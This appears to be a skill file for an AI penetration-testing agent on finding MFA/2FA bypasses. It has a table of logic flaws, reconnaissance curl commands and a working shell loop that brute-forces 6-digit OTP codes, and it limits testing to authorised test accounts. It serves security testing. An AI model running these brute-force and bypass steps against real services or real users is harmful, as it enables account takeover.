---
name: mfa-bypass
description: MFA/2FA logic-flaw testing — response/status tampering, missing rate limits and OTP brute force, OTP reuse and no-expiry, enrollment races, flows that skip the second factor, and remember-me abuse leading to account takeover
---

# MFA / 2FA Bypass

Second-factor logic flaws are pure account takeover. They are common because developers implement the happy path (enter code → success) and forget the negative paths: tampered responses, unlimited guesses, replay, races, and alternate flows that never check the factor. Every bypass here ends in ATO, so weight accordingly.

## Attack Surface
Enumerate every flow that *should* require the second factor, and every flow that changes a security-sensitive setting:
- `/login`, `/login/2fa`, `/api/2fa/verify`, `/mfa/verify`, `/account/security`
- `/account/email`, `/account/password`, `/password/reset`, `/password/reset/confirm`
- `/2fa/enroll`, `/2fa/disable`, `/backup-codes`, `/oauth/authorize`, `/api/session/elevate`
- Alternate entry points for the same action: `/login` vs `/api/login`, web vs mobile API

## Reconnaissance

```bash
TARGET=https://target
HALF='session=<COOKIE_AFTER_PASSWORD_BEFORE_OTP>'

# What does a wrong OTP return? (body + status shape)
curl -s -i -X POST "$TARGET/api/2fa/verify" -H 'Content-Type: application/json' \
  -H "Cookie: $HALF" -d '{"code":"000000"}'

# Rate-limit probe: 20 wrong codes — any 429 / lockout?
for i in $(seq 1 20); do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code}' -X POST "$TARGET/api/2fa/verify" \
    -H 'Content-Type: application/json' -H "Cookie: $HALF" -d "{\"code\":\"$(printf '%06d' $i)\"}")"
done; echo   # all 200/401 and never 429 → brute force is open
```

## Flaw matrix

| Class | Symptom | Bypass |
|---|---|---|
| Response manipulation | server returns `{"success":false}` but client trusts it | intercept → flip to `true` |
| Status-code tamper | 401 vs 200 checked client-side only | rewrite `401 → 200` in proxy |
| Flag in token | `mfa_required=true` in JWT/JSON | edit to `false` (pair with JWT alg flaws) |
| No rate limit | unlimited wrong OTPs | 6-digit OTP = 10⁶; brute over hours |
| Per-IP limit only | limit on attacker IP, not the account | rotate IP / `X-Forwarded-For` |
| OTP reuse | same code valid after use | replay last code in a new session |
| OTP no expiry | yesterday's code still works | mine old SMS/email |
| Backup-code abuse | unlimited tries / never invalidated | brute the backup-code endpoint |
| Race condition | two in-flight verifies both succeed | parallel POSTs (HTTP/2 single-packet) |
| Missing 2FA on a flow | `/login` enforces, `/api/login` does not | use the alternate endpoint |
| Password change re-auth | password change returns full session w/o 2FA | reset → skip 2FA |
| Reset skips 2FA | reset token logs you in without 2FA | abuse the reset link |
| OAuth/SSO skips 2FA | social login returns fully-authed session | log in via Google instead |
| Remember-me | persistent cookie skips 2FA forever | steal remember-me via XSS/log leak |
| Pre-2FA API access | `/api/account` works on half-authed session | call protected APIs before OTP |
| Enrollment race | attacker enrolls own TOTP for victim first | hit `/2fa/enroll` before the victim |

## PoC patterns

```bash
# Response-flip: server says false, SPA navigates on client-side check only
#   Original:  {"success":false,"mfa":"required"}   → rewrite at proxy to {"success":true}
#   Confirmed only if the SERVER-SIDE session is actually elevated afterwards.

# Direct post-2FA access with a half-authed cookie (broken step-up)
curl -s "$TARGET/api/account" -H "Cookie: $HALF"   # returns full account data → bypass

# OTP brute (no rate limit) — stop on first 200
COOKIE="$HALF"
for i in $(seq 0 999999); do
  C=$(printf '%06d' $i)
  R=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$TARGET/api/2fa/verify" \
      -H 'Content-Type: application/json' -H "Cookie: $COOKIE" -d "{\"code\":\"$C\"}")
  [ "$R" = "200" ] && { echo "HIT $C"; break; }
done
```

Race conditions: use Burp **Turbo Intruder** single-packet attack — fire ~30 verify requests with the correct code in one TCP packet; non-atomic attempt counters accept several, and 2FA-disable mutations slip through.

## Validation / False-Positive Discipline
A finding is confirmed only when a flow produces a **fully-authenticated session without presenting the second factor**, the bypass is **repeatable** (not a transient race artifact), it needs only data an attacker can plausibly obtain (creds / phish / XSS), and a PoC reads or writes a 2FA-gated resource. A reflected `{"success":true}` that does not actually elevate the server session is **not** a bypass. Test only against your own seeded test accounts with an authorised scope — never brute or race a real user.

## Severity
A confirmed MFA bypass is the end of the chain: **Critical (account takeover)**. Pair "reset skips 2FA" with a phish, or "remember-me theft via XSS" for persistence surviving a password change.

<!-- Adapted for the 8200 Strix fork from the Decepticon skills library (BitterSecurity/Decepticon, Apache-2.0). -->
